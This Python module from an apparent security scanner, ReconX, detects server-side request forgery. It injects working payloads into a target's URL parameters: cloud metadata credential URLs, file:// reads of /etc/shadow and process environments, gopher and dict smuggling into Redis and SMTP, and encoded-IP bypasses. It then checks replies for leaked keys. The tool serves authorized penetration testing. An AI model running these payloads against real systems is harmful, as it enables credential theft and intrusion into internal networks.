"""
SSRF (Server-Side Request Forgery) Detection Module for ReconX.

This module identifies SSRF vulnerabilities by injecting crafted payloads into
URL parameters that commonly accept URLs or file paths. It tests for internal
network access, cloud metadata endpoint exposure, protocol smuggling, and various
bypass techniques.

ETHICAL USE DISCLAIMER:
    This module is intended for authorized security testing ONLY. Unauthorized
    use of this tool against systems you do not own or have explicit written
    permission to test is illegal and unethical. Always obtain proper
    authorization before conducting any security assessments. The authors assume
    no liability for misuse of this software.
"""

from __future__ import annotations

import asyncio
from datetime import datetime, timezone
from typing import Any
from urllib.parse import (
    parse_qs,
    urlencode,
    urlparse,
    urlunparse,
)

from reconx.core.logger import get_module_logger
from reconx.core.models import ModuleResult, SSRFResult
from reconx.modules.base import ReconModule

logger = get_module_logger(__name__)

# ---------------------------------------------------------------------------
# Payload categories
# ---------------------------------------------------------------------------

INTERNAL_NETWORK_PAYLOADS: list[str] = [
    "http://127.0.0.1",
    "http://127.0.0.1:80",
    "http://127.0.0.1:443",
    "http://127.0.0.1:8080",
    "http://localhost",
    "http://localhost:80",
    "http://localhost:443",
    "http://0.0.0.0",
    "http://0.0.0.0:80",
    "http://[::1]",
    "http://[::1]:80",
    "http://[0000::1]",
    "http://127.1",
    "http://127.0.1",
]

CLOUD_METADATA_PAYLOADS: list[str] = [
    # AWS EC2 metadata (IMDSv1)
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/ami-id",
    "http://169.254.169.254/latest/meta-data/hostname",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/user-data/",
    "http://169.254.169.254/latest/dynamic/instance-identity/document",
    # GCP metadata
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/instance/",
    "http://metadata.google.internal/computeMetadata/v1/project/project-id",
    "http://169.254.169.254/computeMetadata/v1/",
    # Azure IMDS
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    # DigitalOcean metadata
    "http://169.254.169.254/metadata/v1/",
    # Oracle Cloud
    "http://169.254.169.254/opc/v1/instance/",
]

PROTOCOL_SMUGGLING_PAYLOADS: list[str] = [
    "file:///etc/passwd",
    "file:///etc/hostname",
    "file:///etc/shadow",
    "file:///etc/hosts",
    "file:///proc/self/environ",
    "file:///proc/self/cmdline",
    "file:///proc/net/tcp",
    "file:///c:/windows/win.ini",
    "dict://127.0.0.1:11211/stat",
    "dict://127.0.0.1:6379/info",
    "gopher://127.0.0.1:25/_EHLO%20localhost",
    "gopher://127.0.0.1:6379/_INFO",
    "ftp://127.0.0.1",
    "sftp://127.0.0.1",
    "tftp://127.0.0.1/etc/passwd",
    "ldap://127.0.0.1:389",
]

BYPASS_TECHNIQUE_PAYLOADS: list[str] = [
    # Decimal IP for 127.0.0.1
    "http://2130706433",
    # Hex IP for 127.0.0.1
    "http://0x7f000001",
    # Octal IP for 127.0.0.1
    "http://0177.0000.0000.0001",
    # Hex dotted for 127.0.0.1
    "http://0x7f.0x00.0x00.0x01",
    # Shortened hex
    "http://0x7f.1",
    # URL-encoded localhost
    "http://%31%32%37%2e%30%2e%30%2e%31",
    # Double URL-encoded localhost
    "http://%25%33%31%25%33%32%25%33%37%2e%30%2e%30%2e%31",
    # IPv6 mapped IPv4
    "http://[::ffff:127.0.0.1]",
    "http://[::ffff:7f00:1]",
    # DNS rebinding / redirector patterns
    "http://127.0.0.1.nip.io",
    "http://spoofed.burpcollaborator.net",
    # Mixed-case bypass
    "http://LOCALHOST",
    "http://Localhost",
    # AWS metadata with redirect
    "http://169.254.169.254.nip.io/latest/meta-data/",
    # Enclosed alphanumerics (rare bypass)
    "http://①②⑦.⓪.⓪.①",
]

# ---------------------------------------------------------------------------
# Indicators of successful SSRF exploitation
# ---------------------------------------------------------------------------

SSRF_INDICATORS: list[str] = [
    # /etc/passwd contents
    "root:x:0:0",
    "daemon:x:1:1",
    "nobody:x:",
    # AWS metadata
    "ami-id",
    "instance-id",
    "instance-type",
    "local-hostname",
    "local-ipv4",
    "security-credentials",
    "iam/security-credentials",
    "AccessKeyId",
    "SecretAccessKey",
    # GCP metadata
    "computeMetadata",
    "project-id",
    "attributes/",
    # Azure metadata
    '"compute"',
    "azEnvironment",
    # General cloud
    "availabilityZone",
    "instanceType",
    # Windows
    "[extensions]",  # win.ini
    "[fonts]",
    # Process info
    "PATH=",
    "HOME=",
    "HOSTNAME=",
    # Network info
    "sl  local_address",  # /proc/net/tcp header
    # Internal service banners
    "STAT\r\n",  # memcached
    "redis_version",  # redis
    # DNS / hostname leak
    "internal",
    "intranet",
    "corp.",
]

# ---------------------------------------------------------------------------
# Commonly vulnerable URL parameter names
# ---------------------------------------------------------------------------

URL_PARAMS: list[str] = [
    "url",
    "uri",
    "redirect",
    "redirect_url",
    "redirect_uri",
    "return",
    "return_url",
    "returnUrl",
    "next",
    "next_url",
    "dest",
    "destination",
    "target",
    "target_url",
    "file",
    "filename",
    "filepath",
    "path",
    "page",
    "page_url",
    "src",
    "source",
    "img",
    "image",
    "image_url",
    "load",
    "fetch",
    "feed",
    "proxy",
    "link",
    "href",
    "callback",
    "continue",
    "window",
    "data",
    "reference",
    "ref",
    "site",
    "html",
    "val",
    "validate",
    "domain",
    "to",
    "out",
    "view",
    "dir",
    "show",
    "navigation",
    "open",
    "download",
]

# Normalize for case-insensitive matching
_URL_PARAMS_LOWER: set[str] = {p.lower() for p in URL_PARAMS}

# All payloads combined
ALL_PAYLOADS: list[tuple[str, str]] = (
    [("internal_network", p) for p in INTERNAL_NETWORK_PAYLOADS]
    + [("cloud_metadata", p) for p in CLOUD_METADATA_PAYLOADS]
    + [("protocol_smuggling", p) for p in PROTOCOL_SMUGGLING_PAYLOADS]
    + [("bypass_technique", p) for p in BYPASS_TECHNIQUE_PAYLOADS]
)


def _severity_for_category(category: str) -> str:
    """Map payload category to severity level."""
    severity_map: dict[str, str] = {
        "cloud_metadata": "critical",
        "protocol_smuggling": "high",
        "internal_network": "high",
        "bypass_technique": "medium",
    }
    return severity_map.get(category, "medium")


class SSRFDetector(ReconModule):
    """Server-side request forgery detection.

    Identifies SSRF vulnerabilities by injecting crafted payloads into URL
    parameters that commonly accept URLs or file paths.  Tests include internal
    network probes, cloud metadata endpoint access, protocol-handler smuggling,
    and various encoding/IP-format bypass techniques.

    The module compares each injected response against a baseline request for
    the same URL to detect meaningful differences that indicate successful
    server-side fetches.

    Attributes:
        name: Module identifier (``ssrf``).
        description: Human-readable module description.
    """

    name: str = "ssrf"
    description: str = "Server-side request forgery detection"

    # ------------------------------------------------------------------
    # Public API
    # ------------------------------------------------------------------

    async def run(self, target: str, context: dict[str, Any]) -> ModuleResult:
        """Execute SSRF detection against the target.

        Args:
            context: Shared scan context.  May contain ``dirbrute`` results
                (list of discovered URL paths) that will be tested alongside
                the base target URL.

        Returns:
            A :class:`ModuleResult` containing any :class:`SSRFResult` findings.
        """
        start: datetime = datetime.now(timezone.utc)
        results: list[SSRFResult] = []

        try:
            target = self._normalise_target(target)
            candidate_urls: list[str] = self._collect_candidate_urls(
                target, context
            )
            logger.info(
                "[ssrf] Collected %d candidate URL(s) for testing",
                len(candidate_urls),
            )

            if not candidate_urls:
                logger.warning(
                    "[ssrf] No candidate URLs with injectable parameters found"
                )
                return self._build_result(results, start, status="completed")

            semaphore = asyncio.Semaphore(self.max_concurrency)

            tasks: list[asyncio.Task[list[SSRFResult]]] = []
            for url in candidate_urls:
                parsed = urlparse(url)
                params = parse_qs(parsed.query, keep_blank_values=True)
                injectable = self._find_injectable_params(params)
                if not injectable:
                    continue
                for param_name in injectable:
                    tasks.append(
                        asyncio.create_task(
                            self._test_parameter(
                                url, param_name, params, semaphore
                            )
                        )
                    )

            if not tasks:
                logger.info("[ssrf] No injectable parameters identified")
                return self._build_result(results, start, status="completed")

            logger.info(
                "[ssrf] Launching %d parameter test task(s)", len(tasks)
            )
            task_results = await asyncio.gather(*tasks, return_exceptions=True)
            for outcome in task_results:
                if isinstance(outcome, BaseException):
                    logger.error("[ssrf] Task error: %s", outcome)
                    continue
                results.extend(outcome)

            logger.info("[ssrf] Detected %d potential SSRF issue(s)", len(results))
            context["ssrf"] = [r.__dict__ if hasattr(r, "__dict__") else r for r in results]

            return self._build_result(results, start, status="completed")

        except Exception as exc:
            logger.exception("[ssrf] Module failed: %s", exc)
            return self._build_result(
                results, start, status="error", error=str(exc)
            )

    # ------------------------------------------------------------------
    # Internal helpers
    # ------------------------------------------------------------------

    @staticmethod
    def _normalise_target(target: str) -> str:
        """Ensure the target has a scheme so ``urlparse`` works correctly."""
        if not target.startswith(("http://", "https://")):
            return f"https://{target}"
        return target

    def _collect_candidate_urls(
        self, target: str, context: dict[str, Any]
    ) -> list[str]:
        """Build a list of full URLs with query parameters to test.

        Sources:
        1. The target URL itself (if it already has query parameters).
        2. Paths discovered via ``dirbrute`` context that contain query strings.
        3. Synthetic URLs crafted by appending common injectable parameters to
           discovered paths that lack query strings.
        """
        candidates: set[str] = set()
        parsed_target = urlparse(target)

        # 1. Target with its own query string
        if parsed_target.query:
            candidates.add(target)

        # 2. Paths from directory brute-force results
        dirbrute_paths: list[Any] = context.get("dirbrute", [])
        for entry in dirbrute_paths:
            if isinstance(entry, str):
                path = entry
            elif isinstance(entry, dict):
                path = entry.get("url") or entry.get("path", "")
            else:
                path = getattr(entry, "url", "") or getattr(entry, "path", "")
            if path:
                full_url = self._resolve_path(target, str(path))
                parsed_full = urlparse(full_url)
                if parsed_full.query:
                    candidates.add(full_url)
                else:
                    # 3. Append synthetic injectable parameters
                    for param in list(_URL_PARAMS_LOWER)[:10]:
                        synthetic = f"{full_url}?{param}=https://example.com"
                        candidates.add(synthetic)

        # If nothing discovered, create synthetic candidates for the target
        if not candidates:
            base = urlunparse(
                (parsed_target.scheme, parsed_target.netloc, parsed_target.path or "/", "", "", "")
            )
            for param in list(_URL_PARAMS_LOWER)[:10]:
                synthetic = f"{base}?{param}=https://example.com"
                candidates.add(synthetic)

        return list(candidates)

    @staticmethod
    def _resolve_path(target: str, path: str) -> str:
        """Join a base target URL with a discovered path."""
        parsed = urlparse(target)
        if path.startswith(("http://", "https://")):
            return path
        clean_path = path if path.startswith("/") else f"/{path}"
        return urlunparse(
            (parsed.scheme, parsed.netloc, clean_path, "", "", "")
        )

    @staticmethod
    def _find_injectable_params(
        params: dict[str, list[str]],
    ) -> list[str]:
        """Return parameter names that match known SSRF-prone names."""
        return [
            name
            for name in params
            if name.lower() in _URL_PARAMS_LOWER
        ]

    async def _test_parameter(
        self,
        url: str,
        param_name: str,
        original_params: dict[str, list[str]],
        semaphore: asyncio.Semaphore,
    ) -> list[SSRFResult]:
        """Test a single parameter across all payload categories.

        1. Fetch a baseline response with the original parameter value.
        2. For every payload, inject and fetch the response.
        3. Compare against the baseline and check for SSRF indicators.
        """
        results: list[SSRFResult] = []

        async with semaphore:
            # --- Baseline request ---
            baseline_status, baseline_body, _ = await self._fetch(url)
            baseline_length: int = len(baseline_body)

            for category, payload in ALL_PAYLOADS:
                try:
                    injected_url = self._inject_payload(
                        url, param_name, original_params, payload
                    )
                    resp_status, resp_body, resp_headers = await self._fetch(
                        injected_url
                    )

                    if resp_status == 0:
                        # Request failed entirely — skip
                        continue

                    evidence = self._analyse_response(
                        resp_status,
                        resp_body,
                        resp_headers,
                        baseline_status,
                        baseline_length,
                        payload,
                        category,
                    )

                    if evidence:
                        severity = _severity_for_category(category)
                        result = SSRFResult(
                            url=url,
                            parameter=param_name,
                            payload=payload,
                            evidence=evidence,
                            internal_url=payload,
                            severity=severity,
                        )
                        results.append(result)
                        logger.warning(
                            "[ssrf] Potential SSRF: param=%s payload=%s evidence=%s",
                            param_name,
                            payload,
                            evidence,
                        )
                except Exception as exc:
                    logger.debug(
                        "[ssrf] Error testing payload %s on %s: %s",
                        payload,
                        param_name,
                        exc,
                    )

        return results

    @staticmethod
    def _inject_payload(
        url: str,
        param_name: str,
        original_params: dict[str, list[str]],
        payload: str,
    ) -> str:
        """Replace the target parameter value with the SSRF payload."""
        parsed = urlparse(url)
        new_params = {k: v[0] if v else "" for k, v in original_params.items()}
        new_params[param_name] = payload
        new_query = urlencode(new_params)
        return urlunparse(
            (
                parsed.scheme,
                parsed.netloc,
                parsed.path,
                parsed.params,
                new_query,
                parsed.fragment,
            )
        )

    async def _fetch(self, url: str) -> tuple[int, str, dict[str, str]]:
        """Fetch a URL using the shared network utility.

        Returns:
            ``(status_code, body, headers)`` — ``(0, '', {})`` on failure.
        """
        from reconx.utils.network import fetch_url

        try:
            return await fetch_url(url, timeout=int(self.timeout))
        except Exception as exc:
            logger.debug("[ssrf] fetch_url error for %s: %s", url, exc)
            return 0, "", {}

    def _analyse_response(
        self,
        status: int,
        body: str,
        headers: dict[str, str],
        baseline_status: int,
        baseline_length: int,
        payload: str,
        category: str,
    ) -> str | None:
        """Determine whether the response shows signs of SSRF exploitation.

        Checks:
        - Known SSRF indicator strings in the body.
        - Significant body-length difference from baseline (>30 %).
        - Unexpected status-code change hinting at internal routing.
        - Response headers leaking internal hostnames.

        Returns:
            A human-readable evidence string, or ``None`` if no SSRF signal
            is detected.
        """
        evidence_parts: list[str] = []

        # 1. Indicator matching
        body_lower = body.lower()
        for indicator in SSRF_INDICATORS:
            if indicator.lower() in body_lower:
                evidence_parts.append(f"indicator_match:{indicator}")

        # 2. Body-length deviation
        if baseline_length > 0:
            length_ratio = abs(len(body) - baseline_length) / baseline_length
            if length_ratio > 0.30 and len(body) > 0:
                evidence_parts.append(
                    f"body_length_change:{baseline_length}->{len(body)}"
                )
        elif len(body) > 0:
            evidence_parts.append(f"non_empty_response:{len(body)}B")

        # 3. Status-code change (e.g. 200 vs baseline 404)
        if status != baseline_status and status in (200, 301, 302, 500):
            evidence_parts.append(
                f"status_change:{baseline_status}->{status}"
            )

        # 4. Internal hostname leak in headers
        for header_name in ("server", "x-forwarded-for", "x-real-ip", "location"):
            header_val = headers.get(header_name, "")
            if any(
                token in header_val.lower()
                for token in ("127.0.0.1", "localhost", "internal", "10.", "192.168.")
            ):
                evidence_parts.append(
                    f"header_leak:{header_name}={header_val}"
                )

        if evidence_parts:
            return "; ".join(evidence_parts)
        return None

    # ------------------------------------------------------------------
    # Result construction
    # ------------------------------------------------------------------

    def _build_result(
        self,
        results: list[SSRFResult],
        start: datetime,
        *,
        status: str = "completed",
        error: str | None = None,
    ) -> ModuleResult:
        """Create a standardised :class:`ModuleResult`."""
        return ModuleResult(
            module_name=self.name,
            results=results,
            start_time=start,
            end_time=datetime.now(timezone.utc),
            status=status,
            error=error,
            result_count=len(results),
        )
